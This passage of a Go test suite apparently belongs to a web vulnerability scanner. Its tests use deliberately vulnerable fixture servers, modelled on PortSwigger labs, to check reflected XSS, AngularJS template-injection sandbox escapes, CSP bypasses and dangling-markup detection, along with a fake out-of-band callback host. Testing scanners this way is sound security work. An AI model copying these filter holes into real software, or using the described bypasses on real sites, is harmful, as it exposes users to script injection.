			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true finding via the backslash-prepended bypass, got: %+v", findings)
	}
}

// TestTest_JSStringVariants_NoFalsePositiveWhenBreakoutNeverExecutes is
// the direct negative-control complement to the backslash-bypass test
// above, isolating just the weak-static-match-but-real-exec-fails case
// unit-level: jsConfirm (a plain substring search) says a properly-
// escaped quote's payload text is "present" purely because "\'..."
// contains "'..." as a substring -- proving requireExecProof, not
// jsConfirm alone, is what actually keeps this project's own "no false
// positives by design" standard here.
func TestJSConfirm_MatchesEscapedTextTooWeeklyOnItsOwn(t *testing.T) {
	marker := "abc123"
	payload := jsSingleQuoteBuild(marker) // "';bbtoolxssabc123();//"
	// A PROPERLY escaped reflection: the app's own naive escaper turns
	// the payload's own leading "'" into "\'" (one prepended backslash)
	// -- a real, safe, correctly-escaped quote that never closes the
	// string -- but the rest of payload (everything from that quote
	// onward) survives completely untouched right after it, so the
	// escaped text still contains payload verbatim as a substring,
	// which is exactly why this check alone is documented as too weak
	// to report anything on its own.
	escapedBody := `<html><body><script>var x = '\` + payload + `';</script></body></html>`
	if !jsConfirm(escapedBody, "text/html", payload) {
		t.Fatal("expected jsConfirm's naive substring check to (wrongly, on its own) match here -- that's the whole point of this test")
	}
	// This is exactly why every JS-context variant table entry sets
	// requireExecProof: true, never reporting on jsConfirm's word alone.
}

// TestTest_ConfirmsReflectedXSSViaJSTemplateLiteralContext locks in
// PortSwigger's "Reflected XSS into a template literal" lab: user input
// lands inside an EXISTING backtick template literal's own
// interpolation position. "<"/">" are HTML-encoded (defeating every
// tag/script-breakout variant, which all rely on raw angle brackets to
// ever create real markup) while the template-literal variant needs
// neither -- "${...}" is live JS interpolation with no HTML syntax
// involved at all, so it's the only one of the earlier, tag-based
// variants that could ever confirm here.
func TestTest_ConfirmsReflectedXSSViaJSTemplateLiteralContext(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		escaped := strings.NewReplacer("<", "&lt;", ">", "&gt;").Replace(q)
		fmt.Fprintf(w, "<html><body><script>var message = `Hello, %s`;</script></body></html>", escaped)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=world", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "query parameter q") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true finding via template-literal interpolation, got: %+v", findings)
	}
}

// TestTest_JSContextVariants_NoFindingWithoutVerifier locks in that
// every new JS-context variant reports NOTHING at all (not even a
// heuristic-only Medium finding, unlike the original tag-based
// variants -- see TestTest_NilVerifierDowngradesToMediumUnconfirmed)
// when no headless verifier is available, since jsConfirm alone is too
// weak to stand on its own -- see requireExecProof's own doc comment.
func TestTest_JSContextVariants_NoFindingWithoutVerifier(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		escaped := strings.NewReplacer("<", "&lt;", ">", "&gt;").Replace(q)
		fmt.Fprintf(w, "<html><body><script>var message = `Hello, %s`;</script></body></html>", escaped)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=world", "", nil, nil, func(string) {}, nil)
	for _, f := range findings {
		if strings.Contains(f.Title, "query parameter q") {
			t.Errorf("expected no finding for the JS-context-only injection point with no verifier available, got: %+v", f)
		}
	}
}

// TestTest_ConfirmsReflectedXSSViaJSFunctionCallContext locks in the
// function-call-argument-aware variants (jsCallBackslashSingleQuoteBuild
// etc.), added after a real bug found live (2026-09-24): the plain
// jsSingleQuoteBuild/jsBackslashSingleQuoteBuild variants assume a
// STATEMENT-shaped context (var x = 'VALUE';), where a bare "';" is
// already a complete statement -- a value sitting inside a FUNCTION-
// CALL's own argument (react('VALUE'), a real, common event-handler
// shape) needs the call's own "(" closed too, or the injected code is a
// syntax error a real browser correctly refuses to run. react() is a
// real, defined no-op here (not calling an undefined function) --
// otherwise a genuine breakout's own now-syntactically-valid call to it
// would itself throw ReferenceError and never reach the injected probe,
// exactly the live false-negative this test locks in the fix for.
func TestTest_ConfirmsReflectedXSSViaJSFunctionCallContext(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		escaped := strings.ReplaceAll(q, "'", "\\'")
		fmt.Fprintf(w, `<html><body><script>function react(x){}</script><button onclick="react('%s')">Reply</button></body></html>`, escaped)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "query parameter q") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true finding via the function-call-argument backslash bypass, got: %+v", findings)
	}
}

// TestTest_ConfirmsReflectedXSSViaCustomTagAutofocus locks in PortSwigger's
// "most tags/attributes blocked" and "all tags blocked except custom
// ones" labs end to end, against a real headless browser: a blocklist-
// style filter escapes every KNOWN dangerous tag name (script, img,
// svg, iframe, body -- a real, common allowlist-of-known-tags shape)
// but has never heard of a synthesized, hyphenated custom-element name,
// so it passes through untouched. autofocus firing onfocus with zero
// user interaction (no click, no page-visibility tricks) is the part
// that genuinely needs a real browser to prove -- this is NOT something
// a static/heuristic check alone could ever safely claim.
func TestTest_ConfirmsReflectedXSSViaCustomTagAutofocus(t *testing.T) {
	blockedTags := regexp.MustCompile(`(?i)</?(script|img|svg|iframe|body|style|link|meta|object|embed)\b[^>]*>`)
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		escaped := blockedTags.ReplaceAllStringFunc(q, htmlEscape)
		fmt.Fprintf(w, `<html><body>You searched for: %s</body></html>`, escaped)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "query parameter q") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true finding via custom-tag autofocus, got: %+v", findings)
	}
}

// TestTest_NoFindingWhenKnownTagsBlockedAndNoCustomTagSurvives is the
// negative control: a filter that ALSO strips any tag-shaped construct
// generically (not just a known-name blocklist) must produce no finding
// at all -- proving the positive test above is really exercising the
// custom-tag bypass, not some other, unrelated gap.
func TestTest_NoFindingWhenKnownTagsBlockedAndNoCustomTagSurvives(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body>You searched for: %s</body></html>`, htmlEscape(q))
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", nil, nil, func(string) {}, nil)
	for _, f := range findings {
		if strings.Contains(f.Title, "query parameter q") {
			t.Errorf("expected no finding against a fully-escaping app, got: %+v", f)
		}
	}
}

// TestTest_ConfirmsReflectedXSSViaSVGAnimateOnbegin locks in
// PortSwigger's "some SVG markup allowed" lab: a filter that strips
// only the common onerror/onload/onclick event-handler names (and
// blocks the plain custom-tag technique by also stripping unrecognized
// tags) still lets SVG's own <animate onbegin=...> through, since
// onbegin isn't on that common blocklist.
func TestTest_ConfirmsReflectedXSSViaSVGAnimateOnbegin(t *testing.T) {
	anyTagRe := regexp.MustCompile(`(?i)</?[a-z][a-z0-9-]*\b[^>]*>`)
	allowedSVGTagRe := regexp.MustCompile(`(?i)^</?(svg|animate)\b`)
	commonHandlerRe := regexp.MustCompile(`(?i)\s(onerror|onload|onclick)\s*=\s*"[^"]*"`)
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		// Go's RE2 engine has no negative-lookahead support, so
		// "unrecognized tag" is decided per-match in this func instead
		// of inside the regex itself: svg/animate pass through as-is
		// (still subject to the handler-stripping pass below), anything
		// else gets HTML-escaped away, same net effect as a real
		// allowlist-of-known-safe-tags filter.
		filtered := anyTagRe.ReplaceAllStringFunc(q, func(m string) string {
			if allowedSVGTagRe.MatchString(m) {
				return m
			}
			return htmlEscape(m)
		})
		filtered = commonHandlerRe.ReplaceAllString(filtered, "")
		fmt.Fprintf(w, `<html><body>You searched for: %s</body></html>`, filtered)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "query parameter q") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true finding via SVG <animate onbegin>, got: %+v", findings)
	}
	if !strings.Contains(found.Evidence, "onbegin") {
		t.Errorf("expected the SVG onbegin variant specifically to be the one that fired, got evidence: %s", found.Evidence)
	}
}

// TestTest_ConfirmsReflectedXSSViaSVGAnimateHref locks in PortSwigger's
// "event handlers and href attributes blocked" lab: a filter that
// strips EVERY "on*" attribute (not just the common names -- so
// svgAnimateOnbeginBuild's own onbegin is blocked here too, unlike the
// previous test) still lets an <animate attributeName="href"> through,
// since it uses no event-handler attribute at all -- the href only
// becomes a javascript: URI at runtime, on click.
func TestTest_ConfirmsReflectedXSSViaSVGAnimateHref(t *testing.T) {
	anyTagRe := regexp.MustCompile(`(?i)</?[a-z][a-z0-9-]*\b[^>]*>`)
	// svg/animate/a/text (everything svgAnimateHrefBuild's own markup
	// needs) survive; every OTHER tag -- including the plain bare-tag
	// baseline and svgAnimateOnbeginBuild's own <svg><animate
	// onbegin=...> (whose onbegin gets stripped below anyway) -- does
	// not, forcing this test down to the one technique that uses
	// neither an unrecognized tag name nor any "on*" attribute at all.
	allowedTagRe := regexp.MustCompile(`(?i)^</?(svg|animate|a|text)\b`)
	anyHandlerRe := regexp.MustCompile(`(?i)\son[a-z]+\s*=\s*"[^"]*"`)
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		filtered := anyTagRe.ReplaceAllStringFunc(q, func(m string) string {
			if allowedTagRe.MatchString(m) {
				return m
			}
			return htmlEscape(m)
		})
		filtered = anyHandlerRe.ReplaceAllString(filtered, "")
		fmt.Fprintf(w, `<html><body>You searched for: %s</body></html>`, filtered)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "query parameter q") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true finding via SVG <animate attributeName=href> (click-required), got: %+v", findings)
	}
	if !strings.Contains(found.Evidence, "attributeName=") {
		t.Errorf("expected the href-animation variant specifically to be the one that fired, got evidence: %s", found.Evidence)
	}
}

// fakeAngularInterpolatorScript is a minimal, faithful reproduction of
// AngularJS's own core {{...}} interpolation + expression-evaluation
// mechanism -- a "new Function(...)"-based evaluator, exactly what
// makes real AngularJS < 1.6 vulnerable to the
// constructor.constructor(...) sandbox-escape gadget this test locks
// in. Not the real angular.js library (downloading a real, version-
// pinned copy for a unit test would make this test flaky/offline-
// hostile) -- but genuinely running the SAME vulnerable evaluation
// mechanism angularCSTIExecPayload targets, not a simulation of its
// symptom.
const fakeAngularInterpolatorScript = `<script>
(function () {
	var root = document.querySelector('[ng-app]');
	if (!root) return;
	var walk = function (node) {
		if (node.nodeType === 3) {
			var m = node.nodeValue.match(/\{\{(.*?)\}\}/);
			if (m) {
				try {
					var val = new Function('return (' + m[1] + ')')();
					node.nodeValue = node.nodeValue.replace(m[0], String(val));
				} catch (e) {}
			}
		}
		if (node.childNodes) {
			for (var i = 0; i < node.childNodes.length; i++) walk(node.childNodes[i]);
		}
	};
	walk(root);
})();
</script>`

func TestTest_ConfirmsAngularCSTIViaSandboxEscape(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		// The reflected value goes in RAW/unescaped inside the ng-app
		// root -- angular.js is "referenced" via a comment purely to
		// satisfy angularAppRe's own static pre-filter (this fixture
		// never actually loads a real angular.js file).
		fmt.Fprintf(w, `<html><body ng-app><!-- angular.js --><div id="out">%s</div>%s</body></html>`, q, fakeAngularInterpolatorScript)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "Client-Side Template Injection") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true AngularJS CSTI finding, got: %+v", findings)
	}
}

// TestTest_ConfirmsAngularCSTIViaFormField locks in PortSwigger Web
// Security Academy's "DOM XSS in AngularJS expression with angle
// brackets and double quotes HTML-encoded" lab shape: found live
// (2026-09-27) that testAngularCSTI's own precondition (u.RawQuery ==
// "" bails out immediately) meant this lab's search FORM -- whose own
// page carries no query string at all until actually submitted -- was
// never tested, even though the exact same sandbox-escape mechanism
// applies the instant the form is actually submitted. The homepage
// (pageURL, no query string) and the action endpoint both carry the
// ng-app/angular.js marker angularAppRe looks for.
func TestTest_ConfirmsAngularCSTIViaFormField(t *testing.T) {
	mux := http.NewServeMux()
	homepageHTML := `<html><body ng-app><!-- angular.js -->` +
		`<form method=GET action=/search><input type=text name=q><button type=submit>Search</button></form>` +
		`</body></html>`
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, homepageHTML)
	})
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body ng-app><!-- angular.js --><div id="out">%s</div>%s</body></html>`, q, fakeAngularInterpolatorScript)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/", homepageHTML, verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "Client-Side Template Injection") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true AngularJS CSTI finding via the search form field, got: %+v", findings)
	}
	if !strings.Contains(found.Title, "field q") {
		t.Errorf("expected the finding to identify field %q specifically, got title: %s", "q", found.Title)
	}
}

// TestTest_ConfirmsAngularCSTIViaLocationHash locks in PortSwigger Web
// Security Academy's "DOM XSS in AngularJS expression" lab: the
// vulnerable value comes from location.hash (a client-side-only
// source, never sent to the server), not a query parameter. The
// server-side response never reflects anything here at all -- the
// hash-reading script runs entirely in the browser.
func TestTest_ConfirmsAngularCSTIViaLocationHash(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintf(w, `<html><body ng-app><!-- angular.js --><div id="out"></div>
<script>document.getElementById('out').textContent = decodeURIComponent(location.hash.substring(1));</script>
%s</body></html>`, fakeAngularInterpolatorScript)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if findings[i].Exploited && strings.Contains(findings[i].Title, "location.hash") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected an Exploited:true AngularJS CSTI finding via location.hash, got: %+v", findings)
	}
}

// TestTest_NoAngularCSTIFalsePositiveWhenBaselineAlreadyContains49 is
// the fix-#6 regression test: this fixture's ng-app root reflects the
// probe as INERT, unevaluated literal text (no real interpolator runs
// at all here), but the page ALSO renders a completely unrelated "Item
// count: 49" elsewhere -- so the {{7*7}} math probe's own "49" check
// would (wrongly, before this fix) still match, purely by coincidence,
// and report a fabricated CSTI finding for a parameter that was never
// actually live-evaluated at all. The baseline re-check (a harmless,
// non-numeric placeholder in the same parameter) must also see "49"
// present, and skip this candidate entirely.
func TestTest_NoAngularCSTIFalsePositiveWhenBaselineAlreadyContains49(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body ng-app><!-- angular.js --><div id="out">%s</div><p>Item count: 49</p></body></html>`, q)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	for _, f := range findings {
		if strings.Contains(f.Title, "Client-Side Template Injection") {
			t.Errorf("expected no CSTI finding when \"49\" already appears in the page's baseline rendering, unrelated to the probe, got: %+v", f)
		}
	}
}

// TestTest_NoAngularCSTIFindingWhenNotAngularApp is the negative
// control: a page with no ng-app/angular.js reference at all must never
// even attempt a CSTI probe (this fixture's own reflected "{{7*7}}"
// would render as literal text either way, but the pre-filter should
// skip the whole check before ever making a real-browser request).
func TestTest_NoAngularCSTIFindingWhenNotAngularApp(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body><div id="out">%s</div></body></html>`, htmlEscape(q))
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	for _, f := range findings {
		if strings.Contains(f.Title, "Client-Side Template Injection") {
			t.Errorf("expected no CSTI finding/attempt against a non-Angular page, got: %+v", f)
		}
	}
}

// TestTest_ConfirmsAngularCSTIAgainstRealAngularBuild is
// TestTest_ConfirmsAngularCSTIViaSandboxEscape's stronger sibling: that
// test proves the DETECTION/EXPLOIT LOGIC is correct against a small,
// hand-rolled {{...}}-interpolator stand-in; this one proves the exact
// same code path against a REAL, unmodified, MIT-licensed AngularJS
// 1.6.9 build (testdata/angular-1.6.9.min.js -- chosen specifically
// because AngularJS 1.6.0 removed the expression sandbox entirely,
// matching PortSwigger's own sandbox-escape labs, which likewise load
// a sandbox-less 1.6.x build so the universal
// "constructor.constructor(...)" gadget works without needing a
// version-specific bypass), served alongside a page that echoes the
// query param as plain, inert DOM text the app's own template never
// intended as an interpolation point at all -- proving AngularJS's OWN
// real digest cycle evaluates "{{...}}" wherever it finds it in ng-app
// scope, not just a simulated approximation of that behavior.
func TestTest_ConfirmsAngularCSTIAgainstRealAngularBuild(t *testing.T) {
	angularJS, err := os.ReadFile("testdata/angular-1.6.9.min.js")
	if err != nil {
		t.Skipf("testdata/angular-1.6.9.min.js not available: %v", err)
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/angular.js", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/javascript")
		w.Write(angularJS)
	})
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html ng-app><head><script src="/angular.js"></script></head>`+
			`<body><p>No results found for: %s</p></body></html>`, q)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if strings.Contains(findings[i].Title, "Client-Side Template Injection") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected a Client-Side Template Injection finding against a real AngularJS build, got: %+v", findings)
	}
	if !found.Exploited {
		t.Errorf("expected Exploited=true (full sandbox-escape gadget confirmed) against this known-vulnerable, sandbox-less AngularJS 1.6.9 build, got: %+v", found)
	}
}

// TestTest_NoAngularCSTIFindingAgainstRealAngularBuildWithoutNgApp is
// the negative control for the real-build test above: serving the
// SAME real angular.js file but never bootstrapping it with ng-app
// must produce no finding at all -- confirming this isn't just "any
// page with angular.js referenced anywhere" triggering a false
// positive; AngularJS has to actually be RUNNING and scanning the DOM.
func TestTest_NoAngularCSTIFindingAgainstRealAngularBuildWithoutNgApp(t *testing.T) {
	angularJS, err := os.ReadFile("testdata/angular-1.6.9.min.js")
	if err != nil {
		t.Skipf("testdata/angular-1.6.9.min.js not available: %v", err)
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/angular.js", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/javascript")
		w.Write(angularJS)
	})
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		// angular.js is loaded but NOTHING bootstraps it (no ng-app) --
		// angularAppRe's own static pre-filter still matches on the
		// "angular.js" script reference alone, so this specifically
		// exercises the real-browser CSTI probe finding nothing to
		// evaluate it, not the cheaper static pre-filter skipping the
		// check entirely.
		fmt.Fprintf(w, `<html><head><script src="/angular.js"></script></head>`+
			`<body><p>No results found for: %s</p></body></html>`, q)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, nil, func(string) {}, nil)
	for _, f := range findings {
		if strings.Contains(f.Title, "Client-Side Template Injection") {
			t.Errorf("expected no CSTI finding when angular.js is loaded but never bootstrapped (no ng-app), got: %+v", f)
		}
	}
}

// TestTest_ConfirmsAngularCSTINoStringsAgainstRealLabShape locks in the
// real, live-verified (2026-09-25) exploit chain for PortSwigger Web
// Security Academy's "Reflected XSS with AngularJS sandbox escape
// without strings" lab, using the EXACT AngularJS build (1.4.4) and the
// EXACT vulnerable code shape the real lab serves: for every query
// parameter present, `var key = 'NAME'; $scope.query[key] = 'VALUE';
// $scope.value = $parse(key)($scope.query);` -- the parameter's NAME
// (not its value) becomes a live $parse'd expression, and any literal
// quote character sent in either a name or a value gets HTML-entity-
// encoded before it ever reaches this script (neutralizing a plain
// quoted sandbox-escape gadget, which is what makes this lab distinct
// from a plain CSTI). A synthetic fixture using a fake interpolator
// could never exercise this: the real technique depends on AngularJS's
// own internal ensureSafeMemberName/orderBy-filter machinery, which
// only a genuine AngularJS build actually has.
func TestTest_ConfirmsAngularCSTINoStringsAgainstRealLabShape(t *testing.T) {
	angularJS, err := os.ReadFile("testdata/angular-1.4.4.js")
	if err != nil {
		t.Skipf("testdata/angular-1.4.4.js not available: %v", err)
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/angular.js", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/javascript")
		w.Write(angularJS)
	})
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		htmlEscapeQuotesOnly := func(s string) string {
			s = strings.ReplaceAll(s, `'`, "&apos;")
			s = strings.ReplaceAll(s, `"`, "&quot;")
			s = strings.ReplaceAll(s, `<`, "&lt;")
			s = strings.ReplaceAll(s, `>`, "&gt;")
			return s
		}
		// Real lab behavior, verified live (2026-09-25): "search" is
		// always processed FIRST when present, and any OTHER parameter
		// is processed AFTER it (so its $parse'd evaluation is what
		// $scope.value ends up holding) -- matches how a real app would
		// treat "search" as the default field and any other parameter
		// name as an explicit override of which field to evaluate. Go's
		// own map iteration order for r.URL.Query() is randomized, so
		// this fixture must impose that same fixed order explicitly
		// rather than iterate the map directly.
		var script strings.Builder
		script.WriteString("angular.module('labApp', []).controller('vulnCtrl',function($scope, $parse) {\n$scope.query = {};\n")
		emit := func(name, v string) {
			fmt.Fprintf(&script, "var key = '%s';\n$scope.query[key] = '%s';\n$scope.value = $parse(key)($scope.query);\n",
				htmlEscapeQuotesOnly(name), htmlEscapeQuotesOnly(v))
		}
		if vals, ok := r.URL.Query()["search"]; ok {
			for _, v := range vals {
				emit("search", v)
			}
		}
		for name, vals := range r.URL.Query() {
			if name == "search" {
				continue
			}
			for _, v := range vals {
				emit(name, v)
			}
		}
		script.WriteString("});")
		fmt.Fprintf(w, `<html><head><script src="/angular.js"></script></head>`+
			`<body ng-app=labApp><script>%s</script><h1 ng-controller=vulnCtrl>results for {{value}}</h1></body></html>`,
			script.String())
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?search=1", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if strings.Contains(findings[i].Title, "query parameter NAME") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected a CSTI-via-parameter-NAME finding against the real lab shape, got: %+v", findings)
	}
	if !found.Exploited {
		t.Errorf("expected Exploited=true (full quote-free sandbox-escape gadget confirmed via a real alert() dialog), got: %+v", found)
	}
}

// TestTest_ConfirmsAngularCSTIWithCSPViaPrototypeMutation locks in the
// real, live-verified (2026-09-25) exploit chain for PortSwigger Web
// Security Academy's "Reflected XSS with AngularJS sandbox escape and
// CSP" lab, using the EXACT AngularJS build (1.4.4, ng-csp mode) and a
// real Content-Security-Policy header matching the real lab's own
// (script-src 'self', no unsafe-eval). angularCSTIExecPayload's
// constructor.constructor(...) gadget needs Function-constructor-based
// code generation, which this CSP blocks outright -- found live
// (reading Angular 1.4.4's own source) that its CSP/ng-csp interpreted
// evaluator ALSO never lets a bare identifier (alert, window, eval)
// resolve against the real global object, only against the expression's
// own local scope, making every other documented AngularJS CSP-bypass
// technique (which all need to reach a real global function) permanently
// unusable here regardless of sandbox bypass. angularCSPPrototypeMutationExecPayload
// sidesteps this entirely with a plain property assignment on
// Array.prototype (via [].constructor.prototype) -- a real, always-
// reachable object none of ensureSafeObject's specific checks reject.
func TestTest_ConfirmsAngularCSTIWithCSPViaPrototypeMutation(t *testing.T) {
	angularJS, err := os.ReadFile("testdata/angular-1.4.4.js")
	if err != nil {
		t.Skipf("testdata/angular-1.4.4.js not available: %v", err)
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/angular.js", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/javascript")
		w.Write(angularJS)
	})
	mux.HandleFunc("/search", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Security-Policy", "default-src 'self'; script-src 'self'; style-src 'unsafe-inline' 'self'")
		q := r.URL.Query().Get("search")
		fmt.Fprintf(w, `<html><head><script src="/angular.js"></script></head>`+
			`<body ng-app ng-csp><h1>0 search results for '%s'</h1></body></html>`, q)
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	verifier := verifierOrSkip(t)

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?search=1", "", verifier, nil, func(string) {}, nil)
	var found *Finding
	for i := range findings {
		if strings.Contains(findings[i].Title, "Client-Side Template Injection") {
			found = &findings[i]
		}
	}
	if found == nil {
		t.Fatalf("expected a CSTI finding against the real CSP-protected lab shape, got: %+v", findings)
	}
	if !found.Exploited {
		t.Errorf("expected Exploited=true (CSP-safe prototype-mutation gadget confirmed real execution despite the CSP header), got: %+v", found)
	}
}

func TestTest_NilVerifierDowngradesToMediumUnconfirmed(t *testing.T) {
	srv := newFakeVulnerableServer(t)
	defer srv.Close()

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", nil, nil, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatal("expected a finding for the unescaped reflection itself, got none")
	}
	if findings[0].Exploited {
		t.Error("expected Exploited=false with no verifier available to confirm execution")
	}
	if findings[0].Severity != SeverityMedium {
		t.Errorf("severity = %q, want %q with no verifier available", findings[0].Severity, SeverityMedium)
	}
}

// fakeDMConfirmer is a scripted oob.Confirmer for dangling-markup
// tests -- never talks to a real Burp instance. Mirrors ssrf/
// blindoob_test.go's identical fakeConfirmer shape (both packages
// consume the same oob.Confirmer interface the same way), with one
// addition: capturedQuery, when set, lets a test read back whatever
// raw query string a real browser navigation (triggered by send)
// actually delivered to a real httptest server -- the only way a test
// can observe the real, randomly-generated canary testDanglingMarkup
// embeds in its payload, so detail can be built to genuinely contain
// it, exactly like a real Collaborator interaction's own captured
// request path would.
type fakeDMConfirmer struct {
	confirmed      bool
	err            error
	calls          int
	capturedQuery  *string
	detailOverride string
}

func (f *fakeDMConfirmer) Confirm(ctx context.Context, send func(host string) error) (bool, string, error) {
	f.calls++
	if f.err != nil {
		return false, "", f.err
	}
	if err := send("fake-collab-host.oastify.test"); err != nil {
		return false, "", err
	}
	if f.detailOverride != "" {
		return f.confirmed, f.detailOverride, nil
	}
	detail := "real HTTP interaction observed"
	if f.capturedQuery != nil {
		detail += ": " + *f.capturedQuery
	}
	return f.confirmed, detail, nil
}

// newDanglingMarkupFixture serves a page at /search that reflects its
// "q" query parameter completely UNESCAPED into the page body -- real
// dangling markup depends on nothing more than that (no script
// execution, no attribute breakout needed at all) -- and records the
// raw query string of every request it receives into lastQuery, so a
